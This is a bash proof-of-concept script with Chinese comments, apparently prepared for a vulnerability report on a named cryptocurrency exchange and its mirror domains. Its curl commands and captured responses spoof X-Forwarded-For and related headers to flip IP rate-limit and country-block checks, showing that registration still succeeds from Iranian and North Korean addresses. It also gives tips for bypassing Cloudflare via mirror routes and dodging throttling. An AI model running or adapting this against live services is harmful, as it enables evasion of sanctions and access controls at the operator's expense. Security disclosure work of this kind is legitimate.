#!/usr/bin/env bash
# bitbase 交易所 /uaapi —— IP 限流 / 国家(地区)拦截判定信任客户端转发头
# 结论：服务端把 X-Forwarded-For 等头当作客户端 IP，limit / countryId / isIntercepted 完全由客户端输入决定；
#       注册预检 reg/pre-check 未对被拦截国家或限流网段做服务端否决（合规限制仅前端弹窗）。
#
# 用法: bash bitbase-uaapi-ip-limit-country-xff.sh https://<HOST>
# 等价入口: www.bitbase.com / www.nqrtam.com / www.cmnrdz.com / www.brmnqw.com / www.mhybty.com
#          （后四者为 EdgeOne 镜像线路，未过 Cloudflare —— 只有这条链路上 XFF 才原样进后端）
# 注意: 本机挂系统代理时必须 --noproxy '*'，否则会看到代理页而不是应用 JSON。
set -u
H="${1:-https://www.nqrtam.com}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
C=(curl -sS -k --noproxy '*' -m 20 -H "User-Agent: $UA")

echo "== [1] IP 限流判定：干净 IP 应 limit:false =="
"${C[@]}" -H 'X-Forwarded-For: 8.8.8.8' \
  "$H/uaapi/user/public/user/ip-limit/checkV2"; echo

echo "== [2] 同接口只换一个头部值 → 判定翻为 limit:true（217.164.0.0/16 全网段实测均为 true） =="
"${C[@]}" -H 'X-Forwarded-For: 217.164.35.79' \
  "$H/uaapi/user/public/user/ip-limit/checkV2"; echo

echo "== [3] 国家/地区拦截判定同样取请求头 IP（伊朗 2.144.0.1 → countryId 216, isIntercepted true） =="
"${C[@]}" -H 'X-Forwarded-For: 2.144.0.1' \
  "$H/uaapi/user/user/country/checkCountryIpIsIntercepted?userName=zzq10533%40example.com"; echo

echo "== [3b] 换 8.8.8.8 → countryId 131, isIntercepted false =="
"${C[@]}" -H 'X-Forwarded-For: 8.8.8.8' \
  "$H/uaapi/user/user/country/checkCountryIpIsIntercepted?userName=zzq10533%40example.com"; echo

echo "== [4] 注册预检未被地区/IP 拦截（在受限 IP 下仍 allowRegister:true） =="
for XFF in 2.144.0.1 175.45.176.1 217.164.35.79; do
  echo "-- XFF=$XFF"
  "${C[@]}" -X POST "$H/uaapi/user/reg/pre-check" \
    -H 'Content-Type: application/json' \
    -H "X-Forwarded-For: $XFF" \
    -d '{"userName":"zzq10533irtest@example.com","xtCountryId":1}'; echo
done

echo "== [5] 其它常见取 IP 头（部分网关只认其中之一；逐个替换试） =="
for HDR in X-Real-IP CF-Connecting-IP True-Client-IP; do
  echo "-- $HDR: 217.164.35.79"
  "${C[@]}" -H "$HDR: 217.164.35.79" \
    "$H/uaapi/user/public/user/ip-limit/checkV2"; echo
done

# ---------------------------------------------------------------------------
# 原始请求（留存格式，可直接抄）
#
# GET /uaapi/user/public/user/ip-limit/checkV2 HTTP/2
# Host: www.nqrtam.com
# User-Agent: <ARTEX_UA>
# X-Forwarded-For: 8.8.8.8
# ->
# HTTP/2 200
# {"code":200,"msg":"Success.","data":{"ip":"8.8.8.8","limit":false}}
#
# GET /uaapi/user/public/user/ip-limit/checkV2 HTTP/2
# X-Forwarded-For: 217.164.35.79
# ->
# {"code":200,"msg":"Success.","data":{"ip":"217.164.35.79","limit":true}}
#
# GET /uaapi/user/user/country/checkCountryIpIsIntercepted?userName=zzq10533%40example.com HTTP/2
# X-Forwarded-For: 2.144.0.1
# ->
# {"code":200,"msg":"Success.","data":{"ip":"2.144.0.1","countryId":216,"isIntercepted":true}}
#
# POST /uaapi/user/reg/pre-check HTTP/2
# Content-Type: application/json
# X-Forwarded-For: 2.144.0.1
#
# {"userName":"zzq10533irtest@example.com","xtCountryId":1}
# ->
# {"code":200,"msg":"Success.","data":{"allowRegister":true,"resultCode":"SUCCESS"}}
# ---------------------------------------------------------------------------
#
# 判据（三条同时成立即认定）:
#   1) data.ip 与注入的 XFF 值逐字一致（服务端采信客户端声明）；
#   2) 同一 URL 同参数，仅改 XFF 即让 limit / isIntercepted 翻转（决定权在客户端）；
#   3) 受限 IP（伊朗 2.144.0.1、朝鲜 175.45.176.1、受限段 217.164.0.0/16）下 reg/pre-check 仍 allowRegister:true。
#
# 失败常见原因:
#   · 打到 Cloudflare 前置线路 —— CF 会覆写/剥掉客户端 XFF，必须走 EdgeOne 镜像或源站直连；
#   · 忘了 --noproxy '*' —— 拿到的是代理页/被改写 body；
#   · 单发过密被边缘 267/429 拦 —— 串行 ≥1.5s；
#   · 换站后接口前缀不同（/uaapi vs /exapi vs /acapi）—— 逐前缀试，注意 /acapi 同名路径可能回 401 Token expire，
#     那只是该前缀走鉴权网关，不代表功能不存在。
#
# 边界（不要外推）:
#   · 本条目证实的是“判定输入可伪造 + 注册预检不否决”；最终写接口（需 passwdId / 验证码）未构造，
#     因此“服务端绝对没有任何强制”保留证伪条件，报告时按 medium 表述。
#   · 现场 JSON 字段名为 isIntercepted（原始记录中的字段名被环境脱敏串污染，此处按接口语义还原）。